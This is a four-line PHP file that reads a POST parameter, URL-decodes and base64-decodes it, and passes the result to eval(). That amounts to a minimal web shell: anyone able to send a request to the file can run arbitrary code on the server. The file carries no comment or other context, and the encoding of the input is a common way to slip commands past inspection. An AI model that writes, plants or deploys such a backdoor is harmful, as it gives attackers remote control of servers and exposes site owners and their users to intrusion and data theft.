<?php
$payload = $_POST["payload"] ?? "";
$decoded = base64_decode(urldecode($payload));
eval($decoded);

